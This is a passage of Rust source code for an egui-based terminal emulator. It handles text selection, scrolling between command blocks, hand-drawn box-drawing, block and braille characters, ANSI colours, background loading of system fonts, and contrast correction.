                    "save" => BlockAct::Save(b.cmd.clone()),
                    _ => BlockAct::Rerun(b.cmd.clone(), b.trusted),
                });
            }
        }
    }
    if animate {
        ui.ctx().request_repaint_after(std::time::Duration::from_millis(60));
    } else if let Some(d) = tick {
        ui.ctx().request_repaint_after(d);
    }
    act
}

/// The column after the last visible character of row `r` (0: an empty row).
fn row_end(s: &vt100::Screen, r: u16) -> u16 {
    let used = |c: &u16| s.cell(r, *c).is_some_and(|x| x.is_wide_continuation() || !x.contents().trim().is_empty());
    (0..s.size().1.get()).rev().find(used).map_or(0, |c| c + 1)
}

/// How soon a running command's timer ("⏵ 12.3 s", "4m 05s", "2h 03m") needs drawing again
/// after `running_for`: every second, every 30 s once it shows hours.
fn run_tick(running_for: std::time::Duration) -> std::time::Duration {
    if running_for.as_secs() < 3600 { std::time::Duration::from_secs(1) } else { std::time::Duration::from_secs(30) }
}

/// How many chars of the command a block's pill shows in `room` px of `char_w` each: at most 48,
/// none when fewer than 6 would fit (a stub says nothing).
fn pill_cmd_chars(room: f32, char_w: f32) -> usize {
    if !(room > 0.0 && char_w > 0.0) {
        return 0;
    }
    let n = ((room / char_w).floor() as usize).min(48);
    if n < 6 { 0 } else { n }
}

/// Whether a running command's bar pulses: only its first 3 s (a dev server, tail -f or ssh
/// runs for hours and must not cost a frame every 60 ms), and only while the window has focus.
fn pulses(running_for: std::time::Duration, window_focused: bool) -> bool {
    window_focused && running_for < std::time::Duration::from_secs(3)
}

/// The output of block `i` as text (prompt and command line left out).
fn block_output(t: &Session, i: usize) -> String {
    let mut p = t.parser.lock().unwrap();
    let (b, dropped, cursor) = {
        let cb = p.callbacks();
        let Some(b) = cb.blocks.get(i).cloned() else { return String::new() };
        (b, cb.dropped, cb.abs_cursor(p.screen()))
    };
    let Some((s0, _)) = b.start else { return String::new() };
    let end = match b.end {
        Some((l, c)) => l + usize::from(c > 0),
        None => cursor + 1,
    };
    let lines = all_lines(&mut p);
    let mut out: Vec<String> = (s0.max(dropped)..end).filter_map(|l| lines.get(l - dropped)).map(|l| l.trim_end().to_string()).collect();
    while out.last().is_some_and(|l| l.is_empty()) {
        out.pop();
    }
    while out.first().is_some_and(|l| l.is_empty()) {
        out.remove(0);
    }
    out.join("\n")
}

/// Scrolls so absolute line `line` is the top row.
fn scroll_to_line(p: &mut vt100::Parser<Cb>, line: usize) {
    let (dropped, sb) = (p.callbacks().dropped, p.screen().scrollback_len());
    if line < dropped {
        return;
    }
    let off = (dropped + sb).saturating_sub(line).min(sb);
    p.screen_mut().set_scrollback(off);
}

/// The text of selection `sel` ((absolute line, column) pairs, in any order; the end cell is
/// included), also where it reaches into the scrollback. Rows that wrapped are joined, trailing
/// line breaks dropped. None when nothing of it is left (its lines dropped off the top).
fn sel_text(p: &mut vt100::Parser<Cb>, sel: ((usize, u16), (usize, u16))) -> Option<String> {
    let (a, b) = if sel.0 <= sel.1 { sel } else { (sel.1, sel.0) };
    let (dropped, sb) = (p.callbacks().dropped, p.screen().scrollback_len());
    let (rows, cols) = p.screen().size();
    let (rows, cols) = (rows.get() as usize, cols.get());
    let last = dropped + sb + rows - 1;
    if b.0 < dropped || a.0 > last {
        return None;
    }
    let (a, b) = (if a.0 < dropped { (dropped, 0) } else { a }, if b.0 > last { (last, cols - 1) } else { b });
    let cur = p.screen().scrollback();
    let mut out = String::new();
    let (mut line, mut col) = a;
    while line <= b.0 {
        scroll_to_line(p, line);
        let top = p.callbacks().top(p.screen());
        let r0 = (line - top) as u16;
        let r1 = (b.0 - top).min(rows - 1) as u16;
        let end = if top + r1 as usize == b.0 { (b.1 + 1).min(cols) } else { cols };
        let s = p.screen();
        out.push_str(&s.contents_between(r0, col.min(cols - 1), r1, end));
        if top + (r1 as usize) < b.0 && !s.row_wrapped(r1) {
            out.push('\n');
        }
        (line, col) = (top + r1 as usize + 1, 0);
    }
    p.screen_mut().set_scrollback(cur);
    let out = out.trim_end_matches('\n').to_string();
    (!out.is_empty()).then_some(out)
}

/// Selection `sel` as cells of the screen shown now (first line on screen `top`, `rows` rows of
/// `cols`), ordered; cut at the screen's edges, None when none of it is in view.
fn sel_visible(sel: ((usize, u16), (usize, u16)), top: usize, rows: u16, cols: u16) -> Option<((u16, u16), (u16, u16))> {
    let (a, b) = if sel.0 <= sel.1 { sel } else { (sel.1, sel.0) };
    let bottom = top + rows as usize - 1;
    if b.0 < top || a.0 > bottom {
        return None;
    }
    let s = if a.0 < top { (0, 0) } else { ((a.0 - top) as u16, a.1) };
    let e = if b.0 > bottom { (rows - 1, cols - 1) } else { ((b.0 - top) as u16, b.1) };
    Some((s, e))
}

/// Selects every line kept: the scrollback and the screen.
fn select_all(t: &mut Session) {
    let g = t.parser.lock().unwrap();
    let (s, dropped) = (g.screen(), g.callbacks().dropped);
    let last = dropped + s.scrollback_len() + s.size().0.get() as usize - 1;
    let cols = s.size().1.get();
    drop(g);
    t.sel = Some(((dropped, 0), (last, cols - 1)));
}

/// The word under visible cell (`r`, `c`) for a double-click: (first column, last column), None
/// on a blank. The second half of a wide glyph belongs to its word.
fn word_bounds(s: &vt100::Screen, r: u16, c: u16) -> Option<(u16, u16)> {
    let cols = s.size().1.get();
    let word = |c: u16| s.cell(r, c).is_some_and(|x| x.is_wide_continuation() || (!x.contents().is_empty() && !x.contents().chars().all(char::is_whitespace)));
    if !word(c) {
        return None;
    }
    let (mut a, mut b) = (c, c);
    while a > 0 && word(a - 1) {
        a -= 1;
    }
    while b + 1 < cols && word(b + 1) {
        b += 1;
    }
    Some((a, b))
}

/// Dragging a selection with the pointer at `y`: lines to scroll this frame, back (+) above the
/// grid's `top`, forward (-) below its `bottom`, faster the farther out; 0 inside.
fn drag_scroll_step(y: f32, top: f32, bottom: f32) -> i32 {
    if y < top {
        (1 + ((top - y) / 40.0) as i32).min(5)
    } else if y > bottom {
        -(1 + ((y - bottom) / 40.0) as i32).min(5)
    } else {
        0
    }
}

fn select_block(t: &Session, i: usize) {
    let mut p = t.parser.lock().unwrap();
    if let Some(l) = p.callbacks().blocks.get(i).map(|b| b.prompt) {
        scroll_to_line(&mut p, l);
    }
}

/// Ctrl+Shift+Up / Down: the previous / next command's prompt to the top.
fn jump_block(t: &Session, up: bool) {
    let mut p = t.parser.lock().unwrap();
    let top = p.callbacks().top(p.screen());
    let prompts: Vec<usize> = p.callbacks().blocks.iter().filter(|b| b.start.is_some()).map(|b| b.prompt).collect();
    let target = if up { prompts.iter().rev().find(|&&l| l < top).copied() } else { prompts.iter().find(|&&l| l > top).copied() };
    match target {
        Some(l) => scroll_to_line(&mut p, l),
        None if !up => p.screen_mut().set_scrollback(0),
        None => {}
    }
}

/// Enter at a prompt in a shell that sends no C mark (cmd): the command is what was typed
/// between mark B and the cursor.
fn enter_mark(t: &Session) {
    let mut p = t.parser.lock().unwrap();
    let s = p.screen();
    if s.alternate_screen() || p.callbacks().has_c {
        return;
    }
    let cb = p.callbacks();
    let Some(text) = cb.typed(s) else { return };
    let line = cb.abs_cursor(s) + 1;
    p.callbacks_mut().started(line, text, false);
}

fn scroll_to_bottom(t: &Session) {
    let mut p = t.parser.lock().unwrap();
    if p.screen().scrollback() > 0 {
        p.screen_mut().set_scrollback(0);
    }
}

fn term_bg(p: &Palette) -> Color32 {
    if p.dark {
        p.bg
    } else {
        Color32::from_rgb(0xfb, 0xfb, 0xfc)
    }
}

/// The 16 ANSI colors (VS Code's terminal themes).
fn ansi_colors(dark: bool) -> [Color32; 16] {
    let h = |v: u32| Color32::from_rgb((v >> 16) as u8, (v >> 8) as u8, v as u8);
    let d = [0x000000, 0xcd3131, 0x0dbc79, 0xe5e510, 0x2472c8, 0xbc3fbc, 0x11a8cd, 0xe5e5e5, 0x666666, 0xf14c4c, 0x23d18b, 0xf5f543, 0x3b8eea, 0xd670d6, 0x29b8db, 0xffffff];
    let l = [0x000000, 0xcd3131, 0x00bc00, 0x949800, 0x0451a5, 0xbc05bc, 0x0598bc, 0x555555, 0x666666, 0xcd3131, 0x14ce14, 0xb5ba00, 0x0451a5, 0xbc05bc, 0x0598bc, 0xa5a5a5];
    let src = if dark { d } else { l };
    std::array::from_fn(|i| h(src[i]))
}

fn color(c: vt100::Color, ansi: &[Color32; 16], default: Color32, bold: bool) -> Color32 {
    match c {
        vt100::Color::Default => default,
        vt100::Color::Idx(i) if i < 16 => ansi[if bold && i < 8 { i as usize + 8 } else { i as usize }],
        vt100::Color::Idx(i) if i < 232 => {
            let i = i - 16;
            let v = |x: u8| if x == 0 { 0 } else { 55 + x * 40 };
            Color32::from_rgb(v(i / 36), v((i / 6) % 6), v(i % 6))
        }
        vt100::Color::Idx(i) => {
            let g = 8 + (i - 232) * 10;
            Color32::from_rgb(g, g, g)
        }
        vt100::Color::Rgb(r, g, b) => Color32::from_rgb(r, g, b),
    }
}

/// A piece of a character drawn by us instead of the font, in whole pixels (x0, y0, x1, y1).
#[derive(Debug, Clone, PartialEq)]
enum Piece {
    /// A filled box; the second value is how much of the text colour it has (1 = solid).
    Fill([f32; 4], f32),
    /// An open line of this width.
    Line(Vec<[f32; 2]>, f32),
    /// A filled convex shape.
    Shape(Vec<[f32; 2]>),
}

/// Box drawing U+2500–257F as arms, one hex digit each for up, right, down, left:
/// 0 none, 1 light, 2 heavy, 3 double. 0x0000: dashes, arcs and diagonals (see cell_pieces).
#[rustfmt::skip]
const BOX_ARMS: [u16; 128] = [
    0x0101, 0x0202, 0x1010, 0x2020, 0, 0, 0, 0, 0, 0, 0, 0, 0x0110, 0x0210, 0x0120, 0x0220,
    0x0011, 0x0012, 0x0021, 0x0022, 0x1100, 0x1200, 0x2100, 0x2200, 0x1001, 0x1002, 0x2001, 0x2002, 0x1110, 0x1210, 0x2110, 0x1120,
    0x2120, 0x2210, 0x1220, 0x2220, 0x1011, 0x1012, 0x2011, 0x1021, 0x2021, 0x2012, 0x1022, 0x2022, 0x0111, 0x0112, 0x0211, 0x0212,
    0x0121, 0x0122, 0x0221, 0x0222, 0x1101, 0x1102, 0x1201, 0x1202, 0x2101, 0x2102, 0x2201, 0x2202, 0x1111, 0x1112, 0x1211, 0x1212,
    0x2111, 0x1121, 0x2121, 0x2112, 0x2211, 0x1122, 0x1221, 0x2212, 0x1222, 0x2122, 0x2221, 0x2222, 0, 0, 0, 0,
    0x0303, 0x3030, 0x0310, 0x0130, 0x0330, 0x0013, 0x0031, 0x0033, 0x1300, 0x3100, 0x3300, 0x1003, 0x3001, 0x3003, 0x1310, 0x3130,
    0x3330, 0x1013, 0x3031, 0x3033, 0x0313, 0x0131, 0x0333, 0x1303, 0x3101, 0x3303, 0x1313, 0x3131, 0x3333, 0, 0, 0,
    0, 0, 0, 0, 0x0001, 0x1000, 0x0100, 0x0010, 0x0002, 0x2000, 0x0200, 0x0020, 0x0201, 0x1020, 0x0102, 0x2010,
];

/// Characters that must fill their cell to the edges (frames, bars, braille graphs, Powerline
/// separators): a font's glyphs leave gaps or stick out, whatever the line height.
fn is_cell_art(ch: char) -> bool {
    matches!(ch, '\u{2500}'..='\u{259f}' | '\u{2800}'..='\u{28ff}' | '\u{e0b0}'..='\u{e0b3}')
}

/// Solid shapes keep their exact colour: they meet the background of the cell beside them.
fn is_solid_art(ch: char) -> bool {
    matches!(ch, '\u{2580}'..='\u{259f}' | '\u{e0b0}'..='\u{e0b3}')
}

/// `v` points rounded up to a whole number of pixels.
fn whole_px(v: f32, ppp: f32) -> f32 {
    (v * ppp - 0.01).ceil().max(1.0) / ppp
}

/// A band of width `t` centred in `lo..hi`, on whole pixels.
fn mid_band(lo: f32, hi: f32, t: f32) -> (f32, f32) {
    let a = lo + ((hi - lo - t) / 2.0).floor().max(0.0);
    (a, a + t)
}

/// One arm of a box character, as (along from, along to, across from, across to). `low`: the arm
/// to the low side (up or left). `own` / `opp`: the styles of this arm and the one opposite;
/// `sides`: of the two crossing it (low side first). `main`: the cell along the arm, `cross`:
/// across it; `t`: the width of a light line.
fn box_arm(low: bool, own: u16, opp: u16, sides: (u16, u16), main: (f32, f32), cross: (f32, f32), t: f32) -> Vec<[f32; 4]> {
    let width = |k: u16| if k == 2 { 2.0 * t } else { t };
    let (a, b) = sides;
    let rails = mid_band(main.0, main.1, 3.0 * t);
    // Where the arm stops: at the nearer / the farther line of a double crossing it, or through
    // a single line `w` wide.
    let near = if low { rails.0 + t } else { rails.1 - t };
    let far = if low { rails.1 } else { rails.0 };
    let through = |w: f32| {
        let m = mid_band(main.0, main.1, w);
        if low { m.1 } else { m.0 }
    };
    let span = |end: f32| if low { (main.0, end) } else { (end, main.1) };
    let single = [a, b].into_iter().filter(|&k| k == 1 || k == 2).map(width).fold(0.0, f32::max);
    if own != 3 {
        let end = if a == 3 || b == 3 {
            if a == 3 && b == 3 && opp == 0 { near } else { far }
        } else {
            through(if single > 0.0 { single } else { width(own) })
        };
        let (m0, m1) = span(end);
        let c = mid_band(cross.0, cross.1, width(own));
        return vec![[m0, m1, c.0, c.1]];
    }
    let c = mid_band(cross.0, cross.1, 3.0 * t);
    [(a, b, c.0), (b, a, c.1 - t)]
        .into_iter()
        .map(|(side, other, at)| {
            let end = if side == 3 { near } else if other == 3 { far } else { through(if single > 0.0 { single } else { t }) };
            let (m0, m1) = span(end);
            [m0, m1, at, at + t]
        })
        .collect()
}

/// The pieces of `ch` in a cell of whole pixels (x0, y0, x1, y1); none when it is not cell art.
fn cell_pieces(ch: char, cell: [f32; 4]) -> Vec<Piece> {
    let [x0, y0, x1, y1] = cell;
    let (w, h) = (x1 - x0, y1 - y0);
    if !is_cell_art(ch) || w < 3.0 || h < 3.0 {
        return vec![];
    }
    let t = (h / 18.0).round().max(1.0);
    let c = ch as u32;
    let mut out = vec![];
    let fill = |a: f32, b: f32, c: f32, d: f32| Piece::Fill([a, b, c, d], 1.0);
    let (vx, hy) = (mid_band(x0, x1, t), mid_band(y0, y1, t));
    let (cx, cy) = ((vx.0 + vx.1) / 2.0, (hy.0 + hy.1) / 2.0);
    // An eighth of the cell, on a whole pixel; the last one is the edge itself.
    let ex = |n: u32| if n >= 8 { x1 } else { x0 + (w * n as f32 / 8.0).round() };
    let ey = |n: u32| if n >= 8 { y1 } else { y0 + (h * n as f32 / 8.0).round() };
    match c {
        0x2504..=0x250b | 0x254c..=0x254f => {
            let n = match c {
                0x2504..=0x2507 => 3,
                0x2508..=0x250b => 4,
                _ => 2,
            };
            let tw = if c % 2 == 1 { 2.0 * t } else { t };
            let vertical = c % 4 >= 2;
            let (lo, len) = if vertical { (y0, h) } else { (x0, w) };
            for i in 0..n {
                let a = lo + (len * i as f32 / n as f32).round();
                let b = lo + (len * (i + 1) as f32 / n as f32).round();
                // A gap after each dash, so neighbouring cells keep the rhythm.
                let b = b - ((b - a) / 3.0).round().max(1.0);
                if vertical {
                    let m = mid_band(x0, x1, tw);
                    out.push(fill(m.0, a, m.1, b));
                } else {
                    let m = mid_band(y0, y1, tw);
                    out.push(fill(a, m.0, b, m.1));
                }
            }
        }
        0x256d..=0x2570 => {
            // Rounded corners: straight in from the edges, a quarter circle between.
            let (right, down) = (matches!(c, 0x256d | 0x2570), matches!(c, 0x256d | 0x256e));
            let r = (w.min(h) / 2.0).floor();
            let (sx, sy) = (if right { 1.0 } else { -1.0 }, if down { 1.0 } else { -1.0 });
            let mut pts = vec![[cx, if down { y1 } else { y0 }]];
            for i in 0..=6 {
                let ang = std::f32::consts::FRAC_PI_2 * i as f32 / 6.0;
                pts.push([cx + sx * r * (1.0 - ang.cos()), cy + sy * r * (1.0 - ang.sin())]);
            }
            pts.push([if right { x1 } else { x0 }, cy]);
            out.push(Piece::Line(pts, t));
        }
        0x2571..=0x2573 => {
            if c != 0x2572 {
                out.push(Piece::Line(vec![[x0, y1], [x1, y0]], t));
            }
            if c != 0x2571 {
                out.push(Piece::Line(vec![[x0, y0], [x1, y1]], t));
            }
        }
        0x2500..=0x257f => {
            let a = BOX_ARMS[(c - 0x2500) as usize];
            let (up, right, down, left) = (a >> 12, (a >> 8) & 15, (a >> 4) & 15, a & 15);
            for (low, own, opp) in [(true, up, down), (false, down, up)] {
                if own != 0 {
                    out.extend(box_arm(low, own, opp, (left, right), (y0, y1), (x0, x1), t).into_iter().map(|[m0, m1, c0, c1]| fill(c0, m0, c1, m1)));
                }
            }
            for (low, own, opp) in [(true, left, right), (false, right, left)] {
                if own != 0 {
                    out.extend(box_arm(low, own, opp, (up, down), (x0, x1), (y0, y1), t).into_iter().map(|[m0, m1, c0, c1]| fill(m0, c0, m1, c1)));
                }
            }
        }
        0x2580 => out.push(fill(x0, y0, x1, ey(4))),
        0x2581..=0x2588 => out.push(fill(x0, ey(8 - (c - 0x2580)), x1, y1)),
        0x2589..=0x258f => out.push(fill(x0, y0, ex(0x2590 - c), y1)),
        0x2590 => out.push(fill(ex(4), y0, x1, y1)),
        0x2591..=0x2593 => out.push(Piece::Fill([x0, y0, x1, y1], (c - 0x2590) as f32 * 0.25)),
        0x2594 => out.push(fill(x0, y0, x1, ey(1))),
        0x2595 => out.push(fill(ex(7), y0, x1, y1)),
        0x2596..=0x259f => {
            // Quadrants: 1 upper left, 2 upper right, 4 lower left, 8 lower right.
            let q = [4, 8, 1, 1 | 4 | 8, 1 | 8, 1 | 2 | 4, 1 | 2 | 8, 2, 2 | 4, 2 | 4 | 8][(c - 0x2596) as usize];
            for (bit, l, top, r, bottom) in [(1, x0, y0, ex(4), ey(4)), (2, ex(4), y0, x1, ey(4)), (4, x0, ey(4), ex(4), y1), (8, ex(4), ey(4), x1, y1)] {
                if q & bit != 0 {
                    out.push(fill(l, top, r, bottom));
                }
            }
        }
        0x2800..=0x28ff => {
            let d = (w / 4.0).min(h / 8.0).round().max(1.0);
            for (i, (col, row)) in [(0, 0), (0, 1), (0, 2), (1, 0), (1, 1), (1, 2), (0, 3), (1, 3)].into_iter().enumerate() {
                if (c - 0x2800) & (1 << i) != 0 {
                    let x = x0 + (w * (2 * col + 1) as f32 / 4.0 - d / 2.0).round();
                    let y = y0 + (h * (2 * row + 1) as f32 / 8.0 - d / 2.0).round();
                    out.push(fill(x, y, x + d, y + d));
                }
            }
        }
        _ => {
            // Powerline: a triangle pointing right (e0b0) or left (e0b2), or only its outline.
            let m = (y0 + y1) / 2.0;
            let (base, tip) = if c < 0xe0b2 { (x0, x1) } else { (x1, x0) };
            let pts = vec![[base, y0], [tip, m], [base, y1]];
            out.push(if c % 2 == 0 { Piece::Shape(pts) } else { Piece::Line(pts, t) });
        }
    }
    out
}

/// Fonts read from disk by a background thread, waiting to be handed to egui (see want_font).
static FONTS_READ: Mutex<Vec<(&'static str, Vec<u8>)>> = Mutex::new(Vec::new());
const BOLD_FONT: u8 = 1;
const CJK_FONT: u8 = 2;
const KOREAN_FONT: u8 = 4;

/// The family bold text is drawn with, once Consolas Bold is loaded.
fn bold_family() -> egui::FontFamily {
    egui::FontFamily::Name("term-bold".into())
}

/// The font to load for a character no installed font has: Chinese / Japanese or Korean.
fn script_font(ch: char) -> Option<u8> {
    match ch as u32 {
        0x1100..=0x11ff | 0x3130..=0x318f | 0xa960..=0xa97f | 0xac00..=0xd7ff => Some(KOREAN_FONT),
        0x2e80..=0x9fff | 0xf900..=0xfaff | 0xfe30..=0xfe4f | 0xff00..=0xffef | 0x20000..=0x3ffff => Some(CJK_FONT),
        _ => None,
    }
}

/// Reads a Windows font the first time the terminal shows text that needs it (these files are
/// up to 20 MB: never at start, never on the UI thread).
fn want_font(ctx: &egui::Context, which: u8) {
    static ASKED: std::sync::atomic::AtomicU8 = std::sync::atomic::AtomicU8::new(0);
    if ASKED.fetch_or(which, Ordering::Relaxed) & which != 0 {
        return;
    }
    let (name, files): (&'static str, &'static [&'static str]) = match which {
        BOLD_FONT => ("term-bold", &["consolab.ttf"]),
        KOREAN_FONT => ("term-korean", &["malgun.ttf"]),
        _ => ("term-cjk", &["msyh.ttc", "YuGothR.ttc", "msgothic.ttc", "simsun.ttc"]),
    };
    let ctx = ctx.clone();
    let _ = std::thread::Builder::new().name("term-font".into()).spawn(move || {
        if let Some(bytes) = files.iter().find_map(|f| std::fs::read(Path::new(r"C:\Windows\Fonts").join(f)).ok()) {
            FONTS_READ.lock().unwrap().push((name, bytes));
            ctx.request_repaint();
        }
    });
}

/// Hands the fonts read so far to egui; it uses them from the next frame on.
fn add_read_fonts(ctx: &egui::Context) {
    let read = std::mem::take(&mut *FONTS_READ.lock().unwrap());
    for (name, bytes) in read {
        let mut data = egui::FontData::from_owned(bytes);
        // At the level of the regular font (theme.rs moves Consolas down a little).
        if let Some(tweak) = ctx.fonts_mut(|f| f.definitions().font_data.get("consola").map(|d| d.tweak.clone())) {
            data.tweak = tweak;
        }
        let family = if name == "term-bold" { bold_family() } else { egui::FontFamily::Monospace };
        ctx.add_font(egui::FontInsert::new(name, data, vec![egui::InsertFontFamily { family, priority: egui::FontPriority::Lowest }]));
    }
}

/// The least contrast text gets on its cell's background (as other terminals do): black on the
/// dark theme or white on yellow stays legible; colours that already pass are not touched.
const MIN_CONTRAST: f32 = 3.0;

/// `fg` made legible on `bg`. The very same colour for both is hidden on purpose: left alone.
fn legible(fg: Color32, bg: Color32) -> Color32 {
    use crate::theme::contrast;
    if fg == bg || contrast(fg, bg) >= MIN_CONTRAST {
        return fg;
    }
    let toward = if contrast(Color32::WHITE, bg) >= contrast(Color32::BLACK, bg) { Color32::WHITE } else { Color32::BLACK };
    crate::theme::readable(fg, bg, toward, MIN_CONTRAST)
}

/// The grid's geometry and fonts: everything in it is placed by cell, on whole pixels.
struct Grid<'a> {
    painter: egui::Painter,
    area: egui::Rect,
    cw: f32,
    rh: f32,
    ppp: f32,
    font: &'a egui::FontId,
    /// None until the bold font is loaded.
    bold: Option<egui::FontId>,
}

impl<'a> Grid<'a> {
    fn new(ui: &egui::Ui, area: egui::Rect, cw: f32, rh: f32, font: &'a egui::FontId) -> Self {
        let bold = ui.fonts_mut(|f| f.definitions().families.contains_key(&bold_family())).then(|| egui::FontId::new(font.size, bold_family()));
        Self { painter: ui.painter_at(area.expand(8.0)), area, cw, rh, ppp: ui.ctx().pixels_per_point(), font, bold }
    }

    /// Cells `c..c + n` of row `r` in whole pixels: neighbours share their edge, so nothing
    /// shows between them.
    fn px(&self, r: u16, c: u16, n: u16) -> [f32; 4] {
        let x = |c: u16| ((self.area.left() + c as f32 * self.cw) * self.ppp).round();
        let y = |r: u16| ((self.area.top() + r as f32 * self.rh) * self.ppp).round();
        [x(c), y(r), x(c + n), y(r + 1)]
    }

    fn rect(&self, [x0, y0, x1, y1]: [f32; 4]) -> egui::Rect {
        egui::Rect::from_min_max(egui::pos2(x0 / self.ppp, y0 / self.ppp), egui::pos2(x1 / self.ppp, y1 / self.ppp))
    }

    fn font(&self, bold: bool) -> &egui::FontId {
        self.bold.as_ref().filter(|_| bold).unwrap_or(self.font)
    }

    /// Whether `ch` can be laid out in a run with its neighbours: the font has it, one cell wide.
    fn in_step(&self, ch: char, bold: bool) -> bool {
        ch.is_ascii() || {
            let font = self.font(bold);
            self.painter.fonts_mut(|f| f.has_glyph(font, ch) && (f.glyph_width(font, ch) - self.cw).abs() < 0.05)
        }
    }

    fn layout(&self, text: String, font: egui::FontId, fg: Color32, italic: bool) -> Arc<egui::Galley> {
        let mut job = egui::text::LayoutJob::single_section(text, egui::TextFormat { font_id: font, color: fg, italics: italic, ..Default::default() });
        job.wrap.max_width = f32::INFINITY;
        self.painter.layout_job(job)
    }

    /// Neighbouring characters of one style, from column `c` on.
    fn run(&self, text: &mut String, r: u16, c: u16, (fg, bold, italic): (Color32, bool, bool)) {
        if !text.trim().is_empty() {
            let g = self.layout(std::mem::take(text), self.font(bold).clone(), fg, italic);
            self.painter.galley(egui::pos2(self.area.left() + c as f32 * self.cw, self.area.top() + r as f32 * self.rh), g, fg);
        }
        text.clear();
    }

    /// One cell's character (`n` cells wide) placed on its own, so whatever its font makes of it
    /// the rest of the row stays in its columns.
    #[allow(clippy::too_many_arguments)]
    fn glyph(&self, text: &str, r: u16, c: u16, n: u16, (fg, bold, italic): (Color32, bool, bool), bg: Color32) {
        let Some(ch) = text.chars().next() else { return };
        let cell = self.px(r, c, n);
        if is_cell_art(ch) {
            let at = |p: &[f32; 2]| egui::pos2(p[0] / self.ppp, p[1] / self.ppp);
            for piece in cell_pieces(ch, cell) {
                match piece {
                    Piece::Fill(b, part) => {
                        self.painter.rect_filled(self.rect(b), 0.0, if part < 1.0 { crate::kit::mix(bg, fg, part) } else { fg });
                    }
                    Piece::Line(pts, w) => {
                        self.painter.add(egui::Shape::line(pts.iter().map(at).collect(), egui::Stroke::new(w / self.ppp, fg)));
                    }
                    Piece::Shape(pts) => {
                        self.painter.add(egui::Shape::convex_polygon(pts.iter().map(at).collect(), fg, egui::Stroke::NONE));
                    }
                }
            }
            return;
        }
        // The terminal's font, else the interface's (it has the symbols: ✓ ✗ ⏵ …).
        let mut font = self.font(bold).clone();
        let ui_font = egui::FontId::proportional(self.font.size);
        let (own, mono, prop) = self.painter.fonts_mut(|f| (f.has_glyph(&font, ch), f.has_glyph(self.font, ch), f.has_glyph(&ui_font, ch)));
        let mut emoji = false;
        if !own {
            // A wide symbol only the interface has: an emoji.
            emoji = n == 2 && !mono && prop;
            font = if mono || !prop { self.font.clone() } else { ui_font };
            if let Some(which) = script_font(ch).filter(|_| !mono && !prop) {
                want_font(self.painter.ctx(), which);
            }
        }
        let rect = self.rect(cell);
        let mut g = self.layout(text.to_string(), font.clone(), fg, italic);
        if g.size().x > rect.width() + 1.0 {
            // Wider than its cells: smaller, so it does not run into the next character.
            font.size *= rect.width() / g.size().x;
            g = self.layout(text.to_string(), font, fg, italic);
        }
        // A text row a little lower than the cell starts at its top, like the runs beside it.
        // An emoji is centred by its ink: the interface font's own line would lift it out of the cell.
        let y = if emoji && g.mesh_bounds.is_finite() { rect.center().y - g.mesh_bounds.center().y } else if g.size().y <= rect.height() && g.size().y > rect.height() - 1.5 / self.ppp { rect.top() } else { rect.center().y - g.size().y / 2.0 };
        self.painter.galley(egui::pos2(rect.center().x - g.size().x / 2.0, y), g, fg);
    }
}

/// Paints the visible grid: all backgrounds first (so none cuts into a letter of the row above),
/// then the underlines and runs of text with the same style.
fn draw_grid(g: &Grid, s: &vt100::Screen, ansi: [Color32; 16], fg0: Color32, bg0: Color32, sel: Option<((u16, u16), (u16, u16))>, sel_bg: Color32) {
    let (rows, cols) = s.size();
    let (rows, cols) = (rows.get(), cols.get());
    let in_sel = |r: u16, c: u16| sel.is_some_and(|(a, b)| (r, c) >= a && (r, c) <= b);
    let colors_of = |cell: &vt100::Cell, r: u16, c: u16| {
        let mut fg = color(cell.fgcolor(), &ansi, fg0, cell.bold());
        let mut bg = color(cell.bgcolor(), &ansi, bg0, false);
        if cell.inverse() {
            std::mem::swap(&mut fg, &mut bg);
        }
        if in_sel(r, c) {
            bg = sel_bg;
        }
        (fg, bg)
    };
    for r in 0..rows {
        // Cells of one background as one band: (first column, end column, colour).
        let mut band: Option<(u16, u16, Color32)> = None;
        let paint = |band: Option<(u16, u16, Color32)>| {
            if let Some((from, to, b)) = band.filter(|x| x.2 != bg0) {
                g.painter.rect_filled(g.rect(g.px(r, from, to - from)), 0.0, b);
            }
        };
        let mut c = 0;
        while c < cols {
            let Some(cell) = s.cell(r, c) else { break };
            let n = if cell.is_wide() { 2 } else { 1 };
            let bg = colors_of(cell, r, c).1;
            match band.as_mut() {
                Some(b) if b.2 == bg => b.1 = c + n,
                _ => {
                    paint(band);
                    band = Some((c, c + n, bg));
                }
            }
            c += n;
        }
        paint(band);
    }
    // Text colours made legible, by (text, background): few pairs, many cells.
    let mut seen: std::collections::HashMap<(Color32, Color32), Color32> = Default::default();
    let mut wants_bold = false;
    for r in 0..rows {
        let mut run = String::new();
        let mut run_c = 0;
        let mut run_fmt: Option<(Color32, bool, bool)> = None;
        let mut c = 0;
        while c < cols {
            let Some(cell) = s.cell(r, c) else { break };
            if cell.is_wide_continuation() {
                c += 1;
                continue;
            }
            let n = if cell.is_wide() { 2 } else { 1 };
            let text = cell.contents();
            let first = text.chars().next().unwrap_or(' ');
            let (mut fg, bg) = colors_of(cell, r, c);
            if !is_solid_art(first) {
                fg = *seen.entry((fg, bg)).or_insert_with(|| legible(fg, bg));
            }
            if cell.dim() {
                fg = crate::kit::mix(fg, bg, 0.4);
            }
            if cell.underline() {
                // The cell's last pixel row, under spaces too (a form's empty fields).
                let [x0, _, x1, y1] = g.px(r, c, n);
                g.painter.rect_filled(g.rect([x0, y1 - g.ppp.round().max(1.0), x1, y1]), 0.0, fg);
            }
            wants_bold |= cell.bold();
            let fmt = (fg, cell.bold(), cell.italic());
            let alone = n == 2 || is_cell_art(first) || text.chars().nth(1).is_some() || !g.in_step(first, cell.bold());
            if alone || run_fmt != Some(fmt) {
                if let Some(f) = run_fmt {
                    g.run(&mut run, r, run_c, f);
                }
                (run_c, run_fmt) = (c, Some(fmt));
            }
            if alone {
                g.glyph(text, r, c, n, fmt, bg);
                run_fmt = None;
            } else {
                run.push(first);
            }
            c += n;
        }
        if let Some(f) = run_fmt {
            g.run(&mut run, r, run_c, f);
        }
    }
    if wants_bold && g.bold.is_none() {
        want_font(g.painter.ctx(), BOLD_FONT);
    }
}

/// How many lines of scrollback the screen holds right now.
fn max_scrollback(p: &mut vt100::Parser<Cb>) -> usize {
    let cur = p.screen().scrollback();
    p.screen_mut().set_scrollback(usize::MAX);
    let max = p.screen().scrollback();
    p.screen_mut().set_scrollback(cur);
    max
}

/// Line number (0 = oldest line kept) of the top row shown now.
/// Of this screen's own scrollback, not a value shared by every terminal (Code's panel, popped
/// out tabs and the Terminal tab each have theirs).
fn line_of_top(s: &vt100::Screen) -> usize {
    s.scrollback_len().saturating_sub(s.scrollback())
}

